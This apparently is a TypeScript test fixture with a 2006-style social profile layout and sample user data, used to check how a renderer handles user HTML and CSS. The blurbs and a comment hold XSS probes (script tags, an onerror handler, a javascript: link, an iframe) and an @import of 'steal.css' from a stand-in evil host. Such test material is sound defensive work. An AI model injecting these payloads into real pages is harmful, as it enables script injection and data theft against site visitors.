import type { Layout, ProfileData } from "../../src/model.js";

/** A 2006-style profile, written the way a raw-CSS user would. */
export const classicLayout: Layout = {
  version: 1,
  theme: { bg: "#000", text: "#ccc", link: "#ff66cc", "box-bg": "#111", "box-border": "#ff66cc", "title-bg": "#330033" },
  containers: [
    { id: "me", type: "header", placement: { column: "full" } },
    { id: "song", type: "music-player", props: { track: "media:abc123", song: "Helena", artist: "My Chemical Romance", autoplay: true } },
    { id: "contact", type: "contact" },
    { id: "likes", type: "interests", props: { music: "MCR, Taking Back Sunday, The Used", movies: "Donnie Darko" } },
    { id: "elsewhere", type: "links", props: { items: [
      { label: "my art blog", url: "https://example.test/art" },
      { label: "buy my stuff", url: "https://bit.ly/shop" },
      { label: "tip jar", url: "https://ko-fi.com/me" },
    ] } },
    { id: "about", type: "blurbs", placement: { column: "right" }, props: {
      aboutMe: `<p>hi!! <blink>rawr</blink> <img src="https://pics.test/me.gif" onerror="alert(1)"> <a href="https://example.test/zine">my zine</a> <a href="https://bit.ly/shop">shop</a></p><script>alert(1)</script><iframe src="https://evil.test"></iframe>`,
      meet: `<marquee>anyone who likes glitter</marquee><a href="javascript:alert(1)">x</a><span style="color:hotpink;background:url(https://pics.test/s.gif)">sparkle</span>`,
    } },
    { id: "video", type: "embed", placement: { column: "right" }, props: { provider: "youtube", id: "dQw4w9WgXcQ" } },
    { id: "friends", type: "top8", placement: { column: "right" } },
    { id: "wall", type: "comments", placement: { column: "right" } },
  ],
  css: `
body { background: #000 url(https://pics.test/stars.gif) fixed; }
.box { rounded: 6px; box-glow: #ff66cc; }
.box > .title { font-family: "Comic Sans MS", cursive; text-glow: #ff66cc; }
top8 .friend-name { color: lime; }
#song { glitter: url(https://pics.test/glitter.gif); }
@import url(https://evil.test/steal.css);
`,
};

export const sampleData: ProfileData = {
  user: { name: "xXEmoKidXx", picture: "https://media.test/pfp/1.png", headline: "rawr means i love you in dinosaur", mood: "creative", online: true },
  friends: Array.from({ length: 12 }, (_, i) => ({ name: `Friend <${i}>`, url: `/u/${i}`, picture: `https://media.test/pfp/f${i}.png` })),
  comments: [{ author: "Tom?", authorUrl: "/u/tom", date: "Dec 3, 2026", text: "thanks for the add! <script>alert(1)</script>" }],
  actions: [{ label: "Add to Friends", url: "/friends/add/1" }, { label: "Send Message", url: "/messages/new/1" }],
};
